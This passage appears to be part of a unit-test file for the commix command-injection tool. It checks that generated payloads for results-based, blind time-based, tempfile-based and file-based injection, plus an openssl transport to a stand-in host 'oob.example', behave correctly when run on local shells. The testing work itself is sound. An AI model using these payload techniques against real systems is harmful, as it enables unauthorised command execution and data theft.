    self.assertNotIn("echo", rb_payloads.cmd_execution(";", "TAG", "id"))
    settings.PRINT_WITH_ECHO = True
    self.assertNotIn("printf", rb_payloads.cmd_execution(";", "TAG", "id"))

  def test_the_script_trading_printf_for_echo_says_so_before_anything_is_built(self):
    from src.tamper.obfuscation.posix import printf2echo
    settings.PRINT_WITH_ECHO = False
    printf2echo.declare()
    self.assertTrue(settings.PRINT_WITH_ECHO)

class AnOutputIsPrintedAsItWasPrinted(unittest.TestCase):
  """
  'echo' reads the backslashes of what it prints as escapes on some shells and a leading '-n' as an
  option on all of them, so an output carrying either came back changed: 'C:\\temp\\new' as a tab and
  a line break, and '\\c' cut the closing markers off. Each payload is run here through the local
  shell, so it is the shell's reading of what was built that is checked, not its spelling.
  """
  TAG = "QQQQQQ"
  PRINTED = ("C:\\temp\\new", "a\\cb", "a\\\\b", "\\0141", "-n x", "-E")

  def setUp(self):
    self._kept = (settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX, settings.TARGET_OS,
                  settings.RESULTS_BASED_EXACT_OUTPUT, settings.PRINT_WITH_ECHO)
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = "$(", ")"
    settings.TARGET_OS = settings.OS.UNIX
    settings.RESULTS_BASED_EXACT_OUTPUT = False
    settings.PRINT_WITH_ECHO = False

  def tearDown(self):
    (settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX, settings.TARGET_OS,
     settings.RESULTS_BASED_EXACT_OUTPUT, settings.PRINT_WITH_ECHO) = self._kept

  def _command(self, text):
    # Written out a byte at a time, so the command itself carries nothing for a shell to read.
    return "printf '" + "".join("\\%03o" % byte for byte in text.encode("utf-8")) + "'"

  def test_the_plain_reading_prints_the_output_as_it_was_printed(self):
    from src.core.techniques.results_based import rb_payloads
    for text in self.PRINTED:
      payload = rb_payloads.cmd_execution(";", self.TAG, self._command(text))
      done = subprocess.run(["sh", "-c", "true" + payload], capture_output=True)
      found = re.findall((self.TAG * 2 + "(.*)" + self.TAG * 3).encode(), done.stdout, re.S)
      self.assertEqual([text.encode()], found, "the plain reading changed " + repr(text))

  def test_the_plain_reading_still_joins_the_words_with_one_space(self):
    from src.core.techniques.results_based import rb_payloads
    payload = rb_payloads.cmd_execution(";", self.TAG, self._command("a  b\n c\n"))
    done = subprocess.run(["sh", "-c", "true" + payload], capture_output=True)
    self.assertIn((self.TAG * 2 + "a b c" + self.TAG * 2).encode(), done.stdout)

  def test_the_tempfile_reading_stores_the_output_as_it_was_printed(self):
    from src.core.techniques.tempfile_based import tfb_payloads
    import tempfile
    with tempfile.TemporaryDirectory() as work:
      stored = os.path.join(work, "out.txt")
      for text in self.PRINTED:
        subprocess.run(["sh", "-c", "true" + tfb_payloads.oracle_write(";", self._command(text), stored)],
                       capture_output=True)
        with open(stored, "rb") as handle:
          self.assertEqual(text.encode(), handle.read(), "the tempfile reading changed " + repr(text))

  def test_echo_where_asked_for_still_reads_a_plain_output(self):
    from src.core.techniques.results_based import rb_payloads
    settings.PRINT_WITH_ECHO = True
    payload = rb_payloads.cmd_execution(";", self.TAG, self._command("uid=33 gid=33"))
    done = subprocess.run(["sh", "-c", "true" + payload], capture_output=True)
    self.assertIn((self.TAG * 2 + "uid=33 gid=33" + self.TAG * 2).encode(), done.stdout)

class AnOutputEndsWhereItsOwnEndIs(unittest.TestCase):
  """
  The markers ahead of the output and behind it were the same, so where a page showed the output twice with the first copy cut
  short, what closed the reading was the start of the second one: the page between the two came back as part of the output.
  """
  TAG = "QWERTY"
  OUTPUT = "abc 0123456789"

  def setUp(self):
    self._kept = (settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX, settings.TARGET_OS, settings.RESULTS_BASED_EXACT_OUTPUT,
                  settings.PRINT_WITH_ECHO, settings.USER_APPLIED_CMD, dict(settings.TAMPER_SCRIPTS), menu.options.interpreter)
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = settings.NESTING_SUBSTITUTION
    settings.TARGET_OS, settings.PRINT_WITH_ECHO, menu.options.interpreter = settings.OS.UNIX, False, None
    for name in settings.TAMPER_SCRIPTS:
      settings.TAMPER_SCRIPTS[name] = False

  def tearDown(self):
    (settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX, settings.TARGET_OS, settings.RESULTS_BASED_EXACT_OUTPUT,
     settings.PRINT_WITH_ECHO, settings.USER_APPLIED_CMD, scripts, menu.options.interpreter) = self._kept
    settings.TAMPER_SCRIPTS.clear()
    settings.TAMPER_SCRIPTS.update(scripts)

  def _printed(self, exact, output, shell="sh"):
    from src.core.techniques.results_based import rb_payloads
    settings.RESULTS_BASED_EXACT_OUTPUT = exact
    payload = rb_payloads.cmd_execution(";", self.TAG, "printf '" + output + "'")
    return subprocess.run([shell, "-c", "true" + payload], capture_output=True).stdout.decode()

  def _read(self, page):
    from src.core.controller import injector
    class Response(object):
      def read(self, *args):
        return page.encode()
      def info(self):
        return {"Content-Type": "text/html"}
    return injector.injection_results(Response(), self.TAG, "id", settings.INJECTION_TECHNIQUE.RESULTS_BASED, "http://t/", "", 1)

  def test_the_end_is_told_from_the_start_in_both_readings(self):
    for shell in [_ for _ in ("/bin/sh", "/bin/bash", "/bin/dash", "/bin/ksh") if os.path.exists(_)]:
      for exact in (True, False):
        with self.subTest(shell=shell, exact=exact):
          self.assertEqual(self.TAG * 2 + self.OUTPUT + self.TAG * 3, self._printed(exact, self.OUTPUT, shell).strip())

  def test_a_copy_cut_short_anywhere_is_not_read_into_the_next(self):
    for exact, output in ((True, " lead"), (True, self.OUTPUT), (False, self.OUTPUT)):
      whole = self._printed(exact, output).strip()
      for cut in range(len(whole) + 1):
        for page in ("<pre>" + whole[:cut] + "</pre><p>PING x</p><pre>" + whole + "</pre>", "<pre>" + whole + "</pre><p>PING x</p><pre>" + whole[:cut] + "</pre>"):
          with self.subTest(exact=exact, cut=cut, page=page):
            self.assertEqual({output}, set(self._read(page)))

  def test_an_empty_output_is_told_from_no_answer(self):
    self.assertEqual([""], self._read("<pre>" + self._printed(True, "") + "</pre>"))
    self.assertEqual([], self._read("<pre>nothing here</pre>"))

  # An interpreter's own payload, and a page that keeps one marker of the end, close with two as before.
  def test_an_end_of_two_markers_is_still_read(self):
    self.assertEqual([self.OUTPUT], self._read("<pre>" + self.TAG * 2 + self.OUTPUT + self.TAG * 2 + "</pre>"))

  def test_a_windows_page_is_read_as_it_was(self):
    settings.TARGET_OS = settings.OS.WINDOWS
    lines = self.TAG * 2 + "one" + self.TAG * 4 + "two" + self.TAG * 2
    self.assertEqual(["one", "two"], self._read("<pre>" + lines + "</pre>"))

class ATransientOracleMissIsNotReadAsEmptyOutput(unittest.TestCase):
  """
  'output_length' returned the empty string for two unlike reasons - a command that genuinely
  printed nothing, and an oracle that could not answer the question at all - and the retrieval that
  follows, and whoever reports on it afterward, could not tell the two apart.
  """
  class _StubPayloads(object):
    def get_length(self, separator, cmd, candidate, operator="-ge"):
      return "probe"

  class _FakeChannel(object):
    def __init__(self, answers):
      self.separator = ";"
      self._answers = list(answers)

    def ask(self, payload):
      return self._answers.pop(0) if self._answers else None

  def setUp(self):
    from src.core.techniques.boolean_based import bb_handler
    self.bb_handler = bb_handler
    self._saved = (settings.INCOMPLETE_OUTPUT, settings.print_data_to_stdout, settings.BOOLEAN_JITTER_SEEN)
    settings.INCOMPLETE_OUTPUT = False
    settings.print_data_to_stdout = lambda *args: None
    # An oracle that answers consistently, whatever an earlier test has seen.
    settings.BOOLEAN_JITTER_SEEN = False

  def tearDown(self):
    settings.INCOMPLETE_OUTPUT, settings.print_data_to_stdout, settings.BOOLEAN_JITTER_SEEN = self._saved

  def test_an_oracle_that_never_answers_is_flagged(self):
    # Every ask() - including _ask's own retry - comes back None, so the growth search gives up at once.
    channel = self._FakeChannel([])
    length = self.bb_handler.output_length(channel, "id", payloads=self._StubPayloads())
    self.assertEqual("", length)
    self.assertTrue(settings.INCOMPLETE_OUTPUT)

  def test_a_command_that_prints_nothing_is_not_flagged(self):
    # The growth question answers "no" outright, and the bisection that follows answers every
    # question it asks too - a measured zero length, not a miss, so nothing is marked incomplete.
    channel = self._FakeChannel([False, False])
    length = self.bb_handler.output_length(channel, "id", payloads=self._StubPayloads())
    self.assertFalse(length)
    self.assertFalse(settings.INCOMPLETE_OUTPUT)

  def test_retrieve_resets_the_flag_for_its_own_command(self):
    # A miss on one command must not outlive it - the next command's own retrieval starts clean.
    settings.INCOMPLETE_OUTPUT = True
    channel = self._FakeChannel([False, False])
    shell = self.bb_handler.retrieve(channel, "id", payloads=self._StubPayloads())
    self.assertEqual("", shell)
    self.assertFalse(settings.INCOMPLETE_OUTPUT)

@unittest.skipUnless(os.path.exists("/bin/sh"), "needs /bin/sh")
class AWindowsProofWithoutTheSumIsNotAnsweredByAUnixShell(unittest.TestCase):
  """
  Without the sum ('--skip-calc') the Windows decision printed its markers with a bare 'echo', which a
  Unix shell runs as well: a Unix target was confirmed, and named, as Windows. Run through 'cmd /c'
  as the heuristic's proof is, only cmd.exe answers it.
  """
  def setUp(self):
    self._state = (settings.TARGET_OS, settings.SKIP_CALC)
    settings.TARGET_OS, settings.SKIP_CALC = settings.OS.WINDOWS, True

  def tearDown(self):
    settings.TARGET_OS, settings.SKIP_CALC = self._state

  def test_no_separator_has_a_unix_shell_print_the_markers(self):
    from src.core.techniques.results_based import rb_payloads
    tag = "QZXWVY"
    answered, built = [], 0
    for separator in ("&", "&&", "|", "||"):
      payload = rb_payloads.decision(separator, tag, 3, 4)
      if not payload:
        continue
      built += 1
      for sink in ("echo 127.0.0.1", "false"):
        out = subprocess.run(["/bin/sh", "-c", sink + payload], stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, timeout=10).stdout
        if (tag * 3).encode() in out:
          answered.append((separator, sink))
    self.assertEqual(4, built)
    self.assertEqual([], answered)

@unittest.skipUnless(os.path.exists("/bin/bash"), "needs bash")
class AnOutputSentOverOpensslSaysItsLengthInBytes(unittest.TestCase):
  """
  The 's_client' transport says how long the output is in the header before it. Counted with
  '${#name}' in a UTF-8 locale that is characters, not bytes, so a server reading by the header cut a
  non-ASCII output short and nothing said so.
  """
  def test_the_header_gives_the_bytes_the_body_carries(self):
    import shutil
    import tempfile
    from src.core.techniques.oob import oob_payloads
    folder = tempfile.mkdtemp(prefix="commix-openssl-")
    self.addCleanup(shutil.rmtree, folder, True)
    sent = os.path.join(folder, "sent")
    stand_in = os.path.join(folder, "openssl")
    with open(stand_in, "w") as handle:
      handle.write("#!/bin/sh\ncat > '" + sent + "'\n")
    os.chmod(stand_in, 0o755)
    # Three two-byte letters and ' ok': nine bytes, six characters.
    command = oob_payloads._openssl_cmd("oob.example", cmd="printf '\\303\\251\\303\\251\\303\\251 ok'")
    environment = dict(os.environ, PATH=folder + os.pathsep + os.environ.get("PATH", ""), LC_ALL="en_US.UTF-8", LANG="en_US.UTF-8")
    for shell in ("/bin/bash", "/bin/zsh", "/bin/ksh", "/bin/dash"):
      if not os.path.exists(shell):
        continue
      subprocess.run([shell, "-c", command], env=environment, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=10)
      with open(sent, "rb") as handle:
        request = handle.read()
      head, _, body = request.partition(b"\r\n\r\n")
      length = re.search(br"Content-Length: (\d+)", head)
      self.assertEqual((shell, 9), (shell, len(body)))
      self.assertEqual((shell, len(body)), (shell, int(length.group(1))))


class APipeIsClosedOnACommandThatOutlastsIt(unittest.TestCase):
  """
  A shell need only wait for the last command of a pipeline, and ksh waits for nothing else: closed
  on ':', a delay or a request behind the pipe was still running when the shell returned to a caller
  that reads only its standard output. Closed on a 'cat' that reads the pipe to its end, with what the
  target appends left to a ':' behind '||', every shell waits.
  """
  SHELLS = ("/bin/sh", "/bin/bash", "/bin/dash", "/bin/ksh", "/bin/zsh")

  def setUp(self):
    self.was = settings.TARGET_OS, settings.CUSTOM_INJECTION_MARKER
    settings.TARGET_OS, settings.CUSTOM_INJECTION_MARKER = settings.OS.UNIX, False

  def tearDown(self):
    settings.TARGET_OS, settings.CUSTOM_INJECTION_MARKER = self.was

  def _elapsed(self, shell, command):
    import time
    argv = [shell, "--emulate", "sh", "-c", command] if shell.endswith("zsh") else [shell, "-c", command]
    started = time.time()
    subprocess.run(argv, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, timeout=30)
    return time.time() - started

  def _shells(self, names=None):
    shells = [_ for _ in self.SHELLS if os.path.exists(_) and (names is None or _ in names)]
    if not shells:
      self.skipTest("no POSIX shell to run the payload with")
    return shells

  def test_only_the_pipe_ends_on_the_drain(self):
    from src.core.controller import checks
    self.assertEqual("x|" + settings.PIPE_DRAIN, checks.terminate_payload("x", "|"))
    self.assertEqual("x&&" + settings.NO_OPERATION, checks.terminate_payload("x", "&&"))
    self.assertEqual("x||" + settings.NO_OPERATION, checks.terminate_payload("x", "||"))
    self.assertEqual("x;", checks.terminate_payload("x", ";"))
    self.assertEqual("x", checks.terminate_payload("x", "|", keep_output=True))
    # A filter on '-' or on spaces must not meet anything the payload itself did not need.
    self.assertNotIn("-", settings.PIPE_DRAIN)
    self.assertNotIn(" ", settings.PIPE_DRAIN)

  def test_the_drain_outlasts_the_pipe_whatever_the_target_appends(self):
    for shell in self._shells():
      for remainder in ("", " -c 1", " foo bar", " >/dev/null"):
        elapsed = self._elapsed(shell, "sleep 0.2|" + settings.PIPE_DRAIN + remainder)
        self.assertGreaterEqual(elapsed, 0.15, shell + " returned early with " + repr(remainder))

  def test_a_delay_behind_the_pipe_is_seen_on_every_shell(self):
    from src.core.techniques.time_based import tb_payloads
    for shell in self._shells(("/bin/sh", "/bin/ksh")):
      holds = self._elapsed(shell, "echo x" + tb_payloads.decision("|", "abcd", 4, 1, "GET"))
      fails = self._elapsed(shell, "echo x" + tb_payloads.decision("|", "abcd", 5, 1, "GET"))
      self.assertGreaterEqual(holds, 0.9, shell)
      self.assertLess(fails, 0.5, shell)


@unittest.skipUnless(os.path.exists("/bin/sh"), "the question is answered by a POSIX shell")
class TheFileOracleReadsAByteUnderBackticks(unittest.TestCase):
  """
  With backticks in use, the file's byte was read inside a backtick that held another one, which a
  shell reads as two substitutions side by side: every character of a tempfile read came back unread.
  """
  def setUp(self):
    self._state = (settings.TARGET_OS, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX)
    settings.TARGET_OS = settings.OS.UNIX
    settings.CMD_SUB_PREFIX = settings.CMD_SUB_SUFFIX = settings.BACKTICK_SUBSTITUTION
    self.directory = tempfile.mkdtemp()
    self.output = os.path.join(self.directory, "o.txt")
    with open(self.output, "w") as written:
      written.write("AB")

  def tearDown(self):
    settings.TARGET_OS, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = self._state
    shutil.rmtree(self.directory, ignore_errors=True)

  def _holds(self, position, ordinal):
    from src.core.techniques.tempfile_based import tfb_payloads
    payload = tfb_payloads.oracle_get_char(";", self.output, position, ordinal, "-le")
    return subprocess.run(["/bin/sh", "-c", "true" + payload], stdout=subprocess.PIPE, stderr=subprocess.PIPE).returncode == 0

  def test_the_shell_answers_the_question_asked(self):
    self.assertTrue(self._holds(1, 65))
    self.assertFalse(self._holds(1, 66))
    self.assertTrue(self._holds(2, 66))
    self.assertFalse(self._holds(2, 67))


@unittest.skipUnless(os.path.exists("/bin/sh") and shutil.which("python3"), "the payload is run by a POSIX shell and its interpreter")
class AnInterpreterPayloadKeepsItsLineBreakSeparator(unittest.TestCase):
  """
  The line breaks of the interpreter's program are written as carriage returns, and so was the line
  break separating the payload from the value - which a shell does not read as the end of a command.
  """
  def setUp(self):
    self._state = (settings.TARGET_OS, settings.WEB_ROOT)
    settings.TARGET_OS = settings.OS.UNIX
    self.directory = tempfile.mkdtemp()
    settings.WEB_ROOT = self.directory + os.sep

  def tearDown(self):
    settings.TARGET_OS, settings.WEB_ROOT = self._state
    shutil.rmtree(self.directory, ignore_errors=True)

  def test_the_command_runs_after_a_line_break(self):
    from src.core.techniques.file_based import fb_payloads
    payload = fb_payloads.cmd_execution_alter_interpreter(settings.END_LINE.LF, "echo PAIRX", "o.txt")
    subprocess.run(["/bin/sh", "-c", "true" + payload], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    with open(os.path.join(self.directory, "o.txt")) as written:
      self.assertEqual("PAIRX", written.read())


class AWindowsLengthProgramRunsOnTheTargetsPython(unittest.TestCase):
  """
  The time-based length on a Windows target is printed by a one-line program handed to its
  Python - written in a syntax only Python 2 reads, a Python 3 target printed nothing, and no
  length was ever found.
  """
  def test_the_program_compiles_on_the_python_running_now(self):
    from src.core.controller import execution
    cmd, _ = execution.windows_transform_cmd("whoami", settings.INJECTION_TECHNIQUE.TIME_BASED, "python")
    program = re.search(r' -c "(.*)"$', cmd).group(1)
    compile(program, "<target>", "exec")


class ATempfileCharacterIsComparedAsANumberOnEverySeparator(unittest.TestCase):
  """
  Each separator reads the character the output file holds and compares it with a number, so
  the character goes out as its code - on '&' and '&&' it went out as itself, read by the shell
  as a variable name that is not set, and no character was ever read through them.
  """
  def setUp(self):
    self._state = (settings.TARGET_OS, settings.LINUX_PYTHON_INTERPRETER,
                   settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX)
    self.directory = tempfile.mkdtemp()
    self.log = os.path.join(self.directory, "asked.txt")
    # Runs every program but the one that waits, which it writes down instead of waiting on.
    stand_in = os.path.join(self.directory, "python")
    with open(stand_in, "w") as script:
      script.write("#!/bin/sh\ncase \"$2\" in *time.sleep*) printf '%s\\n' \"$2\" >> '" + self.log + "';; *) exec '" + sys.executable + "' \"$@\";; esac\n")
    os.chmod(stand_in, 0o755)
    self.written = os.path.join(self.directory, "o.txt")
    with open(self.written, "w") as output:
      output.write("e\n")
    settings.TARGET_OS = settings.OS.UNIX
    settings.LINUX_PYTHON_INTERPRETER = stand_in
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = "$(", ")"

  def tearDown(self):
    (settings.TARGET_OS, settings.LINUX_PYTHON_INTERPRETER,
     settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX) = self._state
    shutil.rmtree(self.directory)

  def _asked(self, separator, ascii_char):
    from src.core.techniques.tempfile_based import tfb_payloads
    if os.path.exists(self.log):
      os.remove(self.log)
    payload = tfb_payloads.get_char_alter_interpreter(separator, self.written, 1, ascii_char, 1, "GET", operator="-eq")
    subprocess.run(["/bin/sh", "-c", "true" + payload], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    with open(self.log) as asked:
      return asked.read()

  def test_the_character_held_is_waited_on(self):
    for separator in (";", "&", "&&", "|", "||"):
      self.assertIn("time.sleep(1)", self._asked(separator, ord("e")), separator)

  def test_a_character_not_held_is_not(self):
    for separator in (";", "&", "&&"):
      self.assertNotIn("time.sleep(1)", self._asked(separator, ord("f")), separator)

@unittest.skipUnless(os.path.exists("/bin/sh"), "needs /bin/sh")
class AnOrIsAskedThroughAPipeWhateverCameBeforeIt(unittest.TestCase):
  """
  Nothing behind a leading '||' runs after a command that succeeds, so the re-check of a time-based
  finding on it never saw a delay and the finding was dropped, and the tempfile-based technique had
  no payload for it at all. Both are led by a single pipe, as every other timed payload on it is.
  """
  SHELLS = ("/bin/sh", "/bin/bash", "/bin/dash", "/bin/ksh", "/bin/zsh")

  def setUp(self):
    self._state = (settings.TARGET_OS, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX, settings.CUSTOM_INJECTION_MARKER)
    settings.TARGET_OS, settings.CUSTOM_INJECTION_MARKER = settings.OS.UNIX, False
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = settings.NESTING_SUBSTITUTION
    self.directory = tempfile.mkdtemp()
    self.waited = os.path.join(self.directory, "waited")
    self.written = os.path.join(self.directory, "o.txt")

  def tearDown(self):
    settings.TARGET_OS, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX, settings.CUSTOM_INJECTION_MARKER = self._state
    shutil.rmtree(self.directory, ignore_errors=True)

  # Whether the payload waits, behind each command and on each shell; a wait is noted rather than made.
  def _waits(self, payload):
    self.assertTrue(payload)
    answers = set()
    for shell in [_ for _ in self.SHELLS if os.path.exists(_)]:
      for first in ("true", "false"):
        if os.path.exists(self.waited):
          os.remove(self.waited)
        line = "sleep() { [ \"$1\" = 0 ] || echo \"$1\" >>" + self.waited + "; }\n" + first + payload
        argv = [shell, "--emulate", "sh", "-c", line] if shell.endswith("zsh") else [shell, "-c", line]
        subprocess.run(argv, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, stdin=subprocess.DEVNULL, timeout=20)
        answers.add(os.path.exists(self.waited))
    self.assertEqual(1, len(answers), "not one answer for " + payload)
    return answers.pop()

  def test_a_condition_is_answered(self):
    from src.core.techniques.time_based import tb_payloads
    for separator in ("|", "||"):
      self.assertTrue(self._waits(tb_payloads.condition_check(separator, "7 -eq 7", 1, "GET")), separator)
      self.assertFalse(self._waits(tb_payloads.condition_check(separator, "7 -eq 8", 1, "GET")), separator)

  def test_a_tempfile_is_proven_measured_and_read(self):
    from src.core.techniques.tempfile_based import tfb_payloads
    for separator in ("|", "||"):
      self.assertTrue(self._waits(tfb_payloads.decision(separator, 6, "QZWVXK", self.written, 1, "GET")), separator)
      self.assertFalse(self._waits(tfb_payloads.decision(separator, 5, "QZWVXK", self.written, 1, "GET")), separator)
      self.assertTrue(self._waits(tfb_payloads.cmd_execution(separator, "echo hi", 2, self.written, 1, "GET", operator="-eq")), separator)
      self.assertFalse(self._waits(tfb_payloads.cmd_execution(separator, "echo hi", 3, self.written, 1, "GET", operator="-eq")), separator)
      self.assertTrue(self._waits(tfb_payloads.get_char(separator, self.written, 2, ord("i"), 1, "GET", operator="-eq")), separator)
      self.assertFalse(self._waits(tfb_payloads.get_char(separator, self.written, 2, ord("j"), 1, "GET", operator="-eq")), separator)

  def test_nothing_is_built_where_the_substitution_does_not_nest(self):
    from src.core.techniques.tempfile_based import tfb_payloads
    settings.CMD_SUB_PREFIX = settings.CMD_SUB_SUFFIX = settings.BACKTICK_SUBSTITUTION
    for separator in ("|", "||"):
      self.assertFalse(tfb_payloads.cmd_execution(separator, "id", 1, self.written, 1, "GET").strip("|:").replace("cat>/dev/null", ""))

  # What the finding on '||' is for: a target that refuses the drain the plain pipe ends on.
  def test_no_payload_on_it_needs_the_drain(self):
    from src.core.techniques.tempfile_based import tfb_payloads
    for payload in (tfb_payloads.decision("||", 6, "QZWVXK", self.written, 1, "GET"), tfb_payloads.condition_check("||", "1 -eq 1", 1, "GET"),
                    tfb_payloads.cmd_execution("||", "id", 1, self.written, 1, "GET"), tfb_payloads.get_char("||", self.written, 1, 65, 1, "GET")):
      self.assertNotIn(settings.PIPE_DRAIN, payload)
      self.assertTrue(payload.startswith("|") and not payload.startswith("||"), payload)

  # The file is removed through the file-based payload, which led with the '||' itself.
  def test_the_file_is_removed(self):
    from src.core.controller import injector
    from src.core.requests import requests
    from unittest import mock
    sent = []
    def perform_injection(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url):
      sent.append(payload)
      return None, vuln_parameter, payload, prefix, suffix
    def delete(technique):
      with mock.patch.object(requests, "perform_injection", perform_injection), mock.patch("src.utils.session_handler.mark_file_written", lambda *args: None):
        injector.results_based_injection("||", "QZWVXK", settings.DEL + self.written + " " + settings.COMMENT, "", "", " ", "GET", "http://t/", "addr", self.written, None, "", technique)
      return sent[-1]
    payload = delete(settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED)
    for first in ("true", "false"):
      open(self.written, "w").close()
      subprocess.run(["/bin/sh", "-c", first + payload], stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
      self.assertFalse(os.path.exists(self.written), first)
    self.assertTrue(delete(settings.INJECTION_TECHNIQUE.FILE_BASED).startswith("||"))
    settings.TARGET_OS = settings.OS.WINDOWS
    self.assertEqual(delete(settings.INJECTION_TECHNIQUE.FILE_BASED), delete(settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED))


@unittest.skipUnless(os.path.exists("/bin/sh"), "needs /bin/sh")
class ATemporaryFileIsAskedForWhereItWasWritten(unittest.TestCase):
  """
  Whether the web server serves the file was asked of a file in '/tmp' too, which it never does: one
  that could not be removed was recorded as deleted, and one that was gone was called "still served"
  by a site that answers every address. The target itself is asked, through the finding.
  """
  def setUp(self):
    from src.core.requests import requests
    from unittest import mock
    self._state = (settings.TARGET_OS, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX, settings.TIME_RELATED_ATTACK, menu.options.eval_sink, settings.EVAL_GRAMMAR)
    settings.TARGET_OS, settings.TIME_RELATED_ATTACK, menu.options.eval_sink = settings.OS.UNIX, False, None
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = settings.NESTING_SUBSTITUTION
    self.directory = tempfile.mkdtemp()
    self.written = os.path.join(self.directory, "o.txt")
    self.asked = []
    self.target = self._shell
    def perform_injection(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url):
      self.asked.append(payload)
      return self.target(payload), vuln_parameter, payload, prefix, suffix
    for patch in (mock.patch.object(requests, "perform_injection", perform_injection), mock.patch.object(checks, "time_related_timesec", lambda: 3),
                  mock.patch.object(checks, "time_related_shell", lambda exec_time, timesec: exec_time is not None and exec_time >= timesec)):
      patch.start()
      self.addCleanup(patch.stop)

  def tearDown(self):
    (settings.TARGET_OS, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX, settings.TIME_RELATED_ATTACK, menu.options.eval_sink, settings.EVAL_GRAMMAR) = self._state
    shutil.rmtree(self.directory, ignore_errors=True)

  def _shell(self, payload):
    waited = os.path.join(self.directory, "waited")
    if os.path.exists(waited):
      os.remove(waited)
    subprocess.run(["/bin/sh", "-c", "sleep() { [ \"$1\" = 0 ] || echo x >>" + waited + "; }\ntrue" + payload], stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
    return 3 if os.path.exists(waited) else 0

  def _left(self, separator=";"):
    return checks.temp_file_left(separator, "", "", " ", "GET", "http://t/", "addr", self.written)

  def test_there_or_gone_on_every_separator(self):
    for separator in (";", "&", "&&", "|", "||", "\n"):
      open(self.written, "w").close()
      self.assertIs(True, self._left(separator), separator)
      os.remove(self.written)
      self.assertIs(False, self._left(separator), separator)
    self.assertFalse(settings.TIME_RELATED_ATTACK)

  # Not delaying is an answer only from a target that delays when it should.
  def test_a_target_that_never_delays_is_not_an_answer(self):
    self.target = lambda payload: 0
    self.assertIsNone(self._left())
    self.assertEqual(1, len(self.asked))

  def test_a_filter_on_the_question_itself_is_not_an_answer(self):
    for separator in (";", "|"):
      open(self.written, "w").close()
      self.target = lambda payload: 0 if "-e " in payload else self._shell(payload)
      self.assertIsNone(self._left(separator))

  def test_a_target_that_strips_the_dash_is_never_taken_for_gone(self):
    open(self.written, "w").close()
    self.target = lambda payload: self._shell(payload.replace("-e", "e"))
    for separator in (";", "&", "&&", "|", "||"):
      self.assertIsNot(False, self._left(separator), separator)

  def test_a_target_that_stopped_answering_is_not_an_answer(self):
    self.target = lambda payload: None
    self.assertIsNone(self._left())
    self.target = lambda payload: None if self.written in payload else 3
    self.assertIsNone(self._left())

  def test_windows_is_not_asked(self):
    settings.TARGET_OS = settings.OS.WINDOWS
    self.assertIsNone(self._left())
    self.assertEqual([], self.asked)

  # An evaluating sink lists the file: one that is there and empty is still there.
  def test_an_evaluating_sink_is_asked_in_its_own_language(self):
    import time
    from unittest import mock
    from src.core.eval.grammars import python as grammar
    menu.options.eval_sink, settings.EVAL_GRAMMAR = "python", grammar
    def evaluated(payload):
      waits = []
      with mock.patch.object(time, "sleep", waits.append):
        try:
          eval(payload)
        except Exception:
          pass
      return sum(waits)
    self.target = evaluated
    open(self.written, "w").close()
    self.assertIs(True, self._left(""))
    os.remove(self.written)
    self.assertIs(False, self._left(""))


class ATemporaryFileIsCalledDeletedOnlyWhereItIsGone(unittest.TestCase):
  """
  What follows from the target's answer: recorded as deleted only on "gone", and one line otherwise.
  """
  def _delete(self, left, technique=settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED):
    from src.core.controller import handler
    from src.core.techniques.file_based import fb_injector
    from src.utils import session_handler
    from unittest import mock
    said, marked, order = [], [], []
    def asked(*args):
      order.append("asked")
      return left
    def served():
      order.append("served")
      return False
    with mock.patch.object(settings, "print_data_to_stdout", lambda *a, **k: said.append(str(a[0]))), \
         mock.patch.object(session_handler, "check_file_deleted", lambda *a: False), \
         mock.patch.object(session_handler, "mark_file_deleted", lambda *a: marked.append(a)), \
         mock.patch.object(checks, "temp_file_left", asked), mock.patch.object(checks, "output_file_still_served", served), \
         mock.patch.object(fb_injector, "injection", lambda *a: order.append("deleted")):
      handler.delete_previous_shell(";", "TAG", "", "", " ", "GET", "http://t/a", "addr", "/tmp/out.txt", None, "f", technique)
    return [_ for _ in said if "Cleaning up" not in _], bool(marked), order

  def test_gone(self):
    self.assertEqual(([], True, ["deleted", "asked"]), self._delete(False))

  def test_still_there(self):
    said, marked, _ = self._delete(True)
    self.assertFalse(marked)
    self.assertEqual(1, len(said))
    self.assertIn("'/tmp/out.txt') is still on the target", said[0])

  def test_not_known(self):
    said, marked, _ = self._delete(None)
    self.assertFalse(marked)
    self.assertEqual(1, len(said))
    self.assertIn("could not be confirmed", said[0])

  def test_a_file_in_the_document_root_is_asked_for_by_its_address(self):
    self.assertEqual(([], True, ["deleted", "served"]), self._delete(True, settings.INJECTION_TECHNIQUE.FILE_BASED))


@unittest.skipUnless(os.path.exists("/bin/sh"), "needs /bin/sh")
class APlainReadingDoesNotMatchTheOutputAgainstFiles(unittest.TestCase):
  """
  The plain reading prints the output as unquoted words, which the target's shell also matched
  against its files: a '*' in the output came back as a list of the files in the directory it ran in.
